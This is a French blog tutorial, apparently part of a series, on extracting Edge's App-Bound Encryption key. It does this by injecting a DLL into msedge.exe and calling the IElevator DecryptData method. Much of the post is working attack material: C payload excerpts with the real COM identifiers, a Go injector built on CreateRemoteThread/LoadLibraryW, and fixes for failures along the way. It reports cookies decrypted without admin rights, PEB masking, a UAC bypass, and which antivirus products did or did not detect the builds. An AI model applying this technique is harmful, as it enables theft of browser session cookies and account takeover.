---
title: "Injecter dans msedge.exe : récupérer la clé App-Bound d'Edge quand IElevator dit non"
icon: "fas fa-syringe"
order: 2
---

# Edge a dit non : injecter une DLL dans msedge.exe pour récupérer sa clé App-Bound

**Public :** hackers, pentesters certifiés, débutants motivés.
**Labo :** VM Windows 11, Edge 158.0.4370.45, clang/mingw (build de la DLL), Go 1.24 (injecteur).
**Portée :** recherche personnelle sur mon propre labo, rien de destructif, rien de réel exfiltré.
**Date des tests :** 7-8 décembre 2026. Les verdicts AV et les numéros de version cités sont datés : ce qui est « indétecté » aujourd'hui ne le sera pas forcément demain.

> **Suite de l'article précédent** : [ De DPAPI à l'App-Bound Encryption]({% post_url 2026-12-07-abe-ancienne-technique %}). Cet article suppose que tu connais le blob `APPB` et le rôle d'`IElevator`.

Edge m'a forcé à changer de méthode. Chrome acceptait encore un binaire posé au bon endroit ; Edge, lui, vérifie *qui* parle au service d'élévation. Ce post raconte comment je suis passé de « copier l'exe au bon endroit » à « exécuter l'appel dans le navigateur lui-même », avec les erreurs exactes et les impasses.

---

## TL;DR

- Sur Edge 158, l'appel COM `IElevator` est refusé (`0x8004B016`) même quand le binaire est copié dans le dossier d'Edge.
- La solution : exécuter l'appel **dans un vrai `msedge.exe`** en injectant une petite DLL, puis en appelant `DecryptData` (slot 8 de `IElevator3Edge`).
- Injecteur : `OpenProcess` → `VirtualAllocEx` → `WriteProcessMemory(chemin DLL)` → `CreateRemoteThread(LoadLibraryW)`.
- Piège : `LoadLibraryW` d'un module déjà chargé ne relance pas `DllMain` → nom de DLL unique à chaque injection.
- Résultat mesuré : clé de 32 octets, 38/38 cookies v20 Edge déchiffrés, 0 placeholder. En contexte utilisateur non-admin : 108 cookies Edge, 0 placeholder.
- Si tu n'as pas lu le début : [De DPAPI à l'App-Bound Encryption]({% post_url 2026-12-07-abe-ancienne-technique %}) couvre le blob `APPB` et le rôle d'`IElevator`.

---

## Le vocabulaire, en 30 secondes

| Terme | Ce qu'il faut en retenir |
|---|---|
| **Injection de DLL** | Faire charger une DLL dans un autre processus, puis y exécuter du code. Ici : `LoadLibraryW` appelé par un thread créé à distance. |
| **LoadLibraryW** | Charge une DLL depuis un chemin et exécute son `DllMain(DLL_PROCESS_ATTACH)`. Si le module est déjà chargé, Windows rend le handle existant **sans** relancer `DllMain`. |
| **CreateRemoteThread** | Crée un thread dans un autre processus, avec une adresse de départ et un argument. C'est le mécanisme d'exécution de l'injection. |
| **CLSCTX_LOCAL_SERVER** | Demande l'activation de l'objet COM dans un processus serveur séparé (`elevation_service.exe`), pas dans le nôtre. |
| **BSTR** | Chaîne COM avec longueur préfixée, capable de porter des octets binaires (`SysAllocStringByteLen`). |
| **vtable** | Table des méthodes d'une interface COM. `DecryptData` est à l'index 8 pour `IElevator3Edge`. |
| **PEB** | Structure du processus : chemin image et ligne de commande, qu'on lit pour trouver le vrai `msedge.exe`. |
| **loader lock** | Verrou du chargeur Windows, tenu pendant `DllMain`. Faire des appels COM là-dedans peut deadlock : on délègue à un thread. |
| **proxy blanket** | Réglage de sécurité appliqué au proxy COM (`CoSetProxyBlanket`) : niveau d'authentification, d'impersonation, capacités. |
| **dynamic cloaking** | `EOAC_DYNAMIC_CLOAKING` : le proxy COM relaie l'identité de l'appelant à chaque appel au lieu de la figer. Sans ça, l'appel peut partir avec l'identité du service et être refusé. |
| **APPB** | Préfixe du blob de clé ABE dans `Local State` ; le service attend le corps, sans le tag. |

---

## 0. Contexte et prérequis

On reprend là où l'article précédent s'arrête : la voie « copier le binaire dans l'arborescence du navigateur » ne suffit plus pour Edge.

| Élément | Version |
|---|---|
| OS | Windows 11 x64 (VM) |
| Navigateur | Edge 158.0.4370.45 |
| Compilateur DLL | `clang --target=x86_64-w64-mingw32` |
| Injecteur | Go 1.24, `GOOS=windows GOARCH=amd64`, `CGO_ENABLED=0` |
| Outils d'analyse | dumpbin/objdump, Python `comtypes`, OleView.NET |

Une remarque de méthode qui m'a coûté du temps : dès qu'un binaire Windows autonome est en jeu, tout ce qui est utile est dans les octets locaux. Pas besoin de chercher sur le net.

---

## 1. Le problème : la validation de l'appelant

D'abord, on identifie le vrai contrat COM d'Edge 158. La typelib de `elevation_service.exe` se dump avec `comtypes` (ou OleView.NET). Résultat :

- CLSID du service Edge : `{1FCBE96C-1697-43AF-9140-2897C7C69767}`
- Famille actuelle : `IElevator3Edge`, IID `{12B23868-6DCD-4D1A-AD4C-65B0285201FC}`
- Anciens IIDs : `IElevator2Edge {05EB264E-…}`, `IElevator2 {8F7B6792-…}`, `IElevatorEdge {C9C2B807-…}`
- `DecryptData` est au **slot 8** dans cette chaîne d'héritage.

Avec `{12B23868-…}` : `CoCreateInstance` réussit. Puis :

```text
DecryptData -> 0x8004B016 last_error=5 (ERROR_ACCESS_DENIED)
```

Le même test depuis `Edge\Temp\`, depuis `Edge\Application\<version>\` et depuis `Chrome\Temp\` donne le même refus. Le service compare le chemin de l'appelant à ce qu'il attend, et Edge est plus strict que Chrome.

**Conclusion de l'étape :** le chemin ne suffit pas, il faut que l'appel vienne d'un processus `msedge.exe` légitime.

---

## 2. L'idée : exécuter l'appel dans le navigateur

Si le service vérifie l'identité de l'appelant, on lui donne exactement ce qu'il attend : pas un binaire qui ressemble à Edge, mais du code qui tourne **dans** Edge.

Le payload doit :

1. lire `Local State` et extraire la partie APPB de `os_crypt.app_bound_encrypted_key` ;
2. `CoCreateInstance(CLSID Edge, IElevator3Edge)` ;
3. `CoSetProxyBlanket(PKT_PRIVACY, IMPERSONATE, DYNAMIC_CLOAKING)` ;
4. appeler `DecryptData` (slot 8) ;
5. écrire la clé récupérée dans un fichier marqueur.

---

## 3. Choix d'injection : ce qui a été essayé avant

Première tentative : je mappais à la main un petit PE dans le processus cible. Pas de DLL à charger : j'écrivais mes sections à une adresse choisie, puis `CreateRemoteThread` sur le point d'entrée en passant une structure de paramètres (une « fonction table » : les adresses des API dont le payload a besoin, résolues dans mon processus). Pourquoi c'est fragile : chaque API doit être résolue à la main, la structure doit avoir la bonne taille et le bon alignement, et le moindre changement de layout casse tout en silence. Et comme ce n'est pas un module chargé par Windows, il n'y a pas de `DllMain`, pas de `GetModuleFileName`, pas de `FreeLibrary`.

On est passés à une **DLL classique + `LoadLibraryW`**, pour trois raisons :
- `DllMain` s'exécute dans le contexte du processus cible, avec son identité ;
- un fichier DLL peut être remplacé/rebuildé sans retoucher l'injecteur ;
- le chemin du module est trivial à retrouver depuis la DLL elle-même (`GetModuleFileNameW`), ce qui permet de lire un fichier de config à côté.

**Le piège majeur** : `LoadLibraryW` sur un module déjà chargé renvoie le handle existant et **ne relance pas `DllMain`**. Si on réinjecte la même DLL, rien ne se passe. D'où un nom unique par injection (`msobjexp_<random>.dll`) et un fichier de config associé (`<dll>.cfg`).

> **Anecdote.** Ma première injection a parfaitement marché : clé récupérée, fichier écrit. J'ai relancé la même commande pour re-tester… et plus rien, aucune erreur, aucun fichier. J'ai cherché un bug dans l'injecteur, dans COM, dans les droits… avant de percuter : la DLL était déjà chargée dans Edge, donc `LoadLibraryW` ne faisait que rendre son handle. Le nom unique a réglé ça en une ligne.

---

## 4. La DLL payload

Le cœur, en C (extraits) :

```c
static const GUID kEdgeClsid =
 {0x1FCBE96C,0x1697,0x43AF,{0x91,0x40,0x28,0x97,0xC7,0xC6,0x97,0x67}};
static const GUID kEdgeIID3 =
 {0x12B23868,0x6DCD,0x4D1A,{0xAD,0x4C,0x65,0xB0,0x28,0x52,0x01,0xFC}};

// dans un thread dédié (pas sous le loader lock) :
CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
hr = CoCreateInstance(&kEdgeClsid, NULL, CLSCTX_LOCAL_SERVER, &kEdgeIID3, &obj);
CoSetProxyBlanket((IUnknown*)obj,
 RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT, NULL,
 RPC_C_AUTHN_LEVEL_PKT_PRIVACY, RPC_C_IMP_LEVEL_IMPERSONATE,
 NULL, EOAC_DYNAMIC_CLOAKING);

BSTR in = SysAllocStringByteLen((const char*)body, bodyLen); // body = APPB sans le tag (4 octets ASCII "APPB" retirés)
void** vt = *(void***)obj;
hr = ((DecryptDataFn)vt[8])(obj, in, &out, &lastErr);
```

Détails qui font la différence :

- **thread dédié** : on ne fait jamais d'appel COM dans `DllMain` (loader lock) ;
- **`EOAC_DYNAMIC_CLOAKING` (0x40) n'est pas décoratif** : c'est lui qui fait que chaque appel COM part avec l'identité de l'appelant (le processus Edge) et non celle figée du service. Si tu le retires en simplifiant, tu récupères un refus sans explication ;
- `blob += 4` pour retirer `APPB` (4 octets ASCII) : le service attend le corps, pas le tag ;
- `SysAllocStringByteLen` pour un BSTR binaire (pas `SysAllocString`) ;
- la taille de `out` se lit avec `SysStringByteLen` (32 octets attendus).

La DLL lit son chemin `Local State` dans `<dll>.cfg` (`localstate=<path>`), ce qui permet de gérer Edge stable, Beta, Dev et SxS sans recompiler, et écrit la clé dans `C:\Windows\SystemTemp\edge_abe_key.bin` ou, si non-admin, dans `%TEMP%`.

---

## 5. L'injecteur, et le bug qui m'a rendu fou

En Go, sans dépendance :

```go
// 0x1F0FFF = PROCESS_ALL_ACCESS : c'est la version FINALE (celle qui marche).
// La version buggée n'ouvrait qu'avec PROCESS_QUERY_LIMITED_INFORMATION (0x1000) :
// OpenProcess réussissait, puis ReadProcessMemory échouait silencieusement.
h, _ := windows.OpenProcess(0x1F0FFF, false, pid)
remote, _, _ := procVirtualAllocEx.Call(uintptr(h), 0, size, 0x3000, 0x04)
procWriteProcessMemory.Call(uintptr(h), remote, uintptr(unsafe.Pointer(&path16[0])), size, ...)
k32, _, _ := procGetModuleHandleW.Call(uintptr(unsafe.Pointer(u16ptr("kernel32.dll"))))
loadLib, _, _ := procGetProcAddress.Call(k32, uintptr(unsafe.Pointer(ansip("LoadLibraryW"))))
th, _, _ := procCreateRemoteThread.Call(uintptr(h), 0, 0, loadLib, remote, 0, ...)
```

Comment on choisit le bon `msedge.exe` : il y a plusieurs processus (renderer, GPU, network…). Le navigateur est celui dont la ligne de commande ne contient **aucun** `--type=`. On la lit via `NtQueryInformationProcess` → PEB → `RTL_USER_PROCESS_PARAMETERS`.

Le bug qu'on a trouvé là : `OpenProcess` avec `PROCESS_QUERY_LIMITED_INFORMATION` seul laisse passer l'ouverture, mais `ReadProcessMemory` échoue ensuite. Il faut ajouter `PROCESS_VM_READ`. Avant ce correctif, la découverte du processus navigateur ne trouvait jamais rien, alors qu'Edge tournait.

> **Anecdote.** Je lançais mon injecteur en boucle et il me répondait « no msedge.exe browser process found » alors que le Gestionnaire des tâches en montrait une douzaine. J'accusais mon parsing de la ligne de commande, les offsets du PEB, le fait que le process soit élevé… C'était juste un droit manquant : `OpenProcess` réussissait, donc aucune erreur visible, et `ReadProcessMemory` renvoyait zéro en silence. Depuis, je logue le `lastErr` de chaque appel Win32, même ceux qui « ont l'air » de marcher.

---

## 6. Les difficultés, et ce qu'elles ont appris

| Erreur / symptôme | Cause | Correctif |
|---|---|---|
| `0x8004B016` `last_error=5` | validation de l'appelant | exécuter dans `msedge.exe` |
| `E_NOINTERFACE` | IID obsolète | dumper la typelib, tester les IIDs de la famille |
| Crash `0xc0000005` | vtable lue un cran trop tôt | `vt := *(void***)obj` |
| `CreateProcess` échoue en `14001` (SxS) | PEB masqué en permanence | `pebRestore()` avant tout spawn |
| Rien ne se passe à la 2e injection | `LoadLibraryW` d'un module déjà chargé | nom de DLL unique |
| `adddynlib: unsupported binary format` | `CGO_ENABLED=1` avec mingw | `CGO_ENABLED=0` |
| L'exe posé dans `Application\` ne s'exécute pas | Edge le relaie avec `--do-not-de-elevate` | utiliser `Edge\Temp\` |

La plus instructive : `0x8004B016` n'est pas une erreur de paramètre, c'est un **refus d'identité**. Une fois qu'on l'a compris, tout le reste (injecter, masquer, copier) devenait secondaire.

> **Anecdote.** Le masque PEB m'a aussi joué un tour : je le laissais en place pendant tout le processus, et d'un coup mes `CreateProcess` se sont mis à échouer avec l'erreur SxS `14001`. Un parent qui ment sur son propre chemin casse l'activation des manifestes de tous ses enfants. La correction : `pebRestore()` avant chaque spawn, remasquer après si besoin.

---

## 7. Résultats mesurés

| Contexte | Résultat |
|---|---|
| Injection dans `msedge.exe`, admin | clé 32 o, `hr=0` |
| Validation cookies v20 Edge | 38/38 déchiffrés, 0 placeholder |
| Contexte utilisateur non-admin | clé récupérée, 108 cookies Edge, 0 placeholder |
| Chrome via helper IElevator, non-admin | placeholders (copie dans `Program Files` refusée) → Chrome exige l'admin dans cette voie (à suivre si je pousse l'injection dans `chrome.exe`) |

Sortie type :

```text
[*] target msedge.exe pid=11152
[*] injecting unique copy C:\Windows\SystemTemp\msobjexp_83861aff.dll
[+] LoadLibraryW ok, module base in target = 0x7360000
stage=5 hr=0x00000000 lastErr=0 keyLen=32 keyWritten=1
```

---

## 8. Ce que ça ne fait pas (limites)

- **Chrome sans admin** : pas encore, il faudrait injecter dans `chrome.exe` au lieu de copier dans `Program Files`.
- **ARM64** : non couvert.
- **Détections AV (mesuré le 7-8 décembre 2026)** : à cette date, Defender (signatures 1.463.649.0) et ClamAV 1.5.5 ne détectaient pas ces builds ; Kaspersky avait détecté les anciens builds (`HEUR:Exploit.Win32.BypassUAC.b`, lié au bypass UAC, retiré depuis du build par défaut) ; VirusTotal reste le thermomètre biaisé du partage d'échantillons. Ces résultats sont un instantané : les signatures évoluent, re-teste avant de conclure. Ce n'est pas un outil d'évasion EDR.
- **DBSC / Device Bound Session Credentials** : les cookies liés au device restent inutilisables ailleurs même volés.

> **Anecdote.** La détection Kaspersky n'est pas tombée sur l'injection : elle visait le bypass UAC (`HEUR:Exploit.Win32.BypassUAC.b`), c'est-à-dire l'auto-élévation. On a donc sorti tout ce code du build par défaut (build tag `uacbypass`) et rendu l'élévation opt-in. Le résultat VT est passé de 14 à 8 détections sur la variante stripée (mesuré le 8 décembre 2026), et l'ABE Edge continue de fonctionner sans élévation.

---

## 9. Ressources utilisées

- Chromium : `chrome/elevation_service/caller_validation.cc`, `elevation_service_idl.idl`.
- xaitax, *Chrome-App-Bound-Encryption-Decryption* et ses deep dives Edge/IElevator2.
- Article 52pojie sur le déballage de l'ABE d'Edge (injection dans `msedge.exe` + `CoSetProxyBlanket`).
- Python `comtypes` pour l'introspection de typelib, OleView.NET pour la vue COM.
- Mes propres notes de session : c'est là que les erreurs exactes et les GUIDs ont été capitalisés.

---

## Références

- Google Security Blog, [*Improving the security of Chrome cookies on Windows*](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html), juillet 2024.

---

*Et toi, dans ton labo : tu as déjà eu un `0x8004B016` qui ne voulait rien dire ? Ou une injection qui marche une fois sur deux sans raison ? Raconte, je suis curieux de savoir si Edge t'a traité aussi mal.*
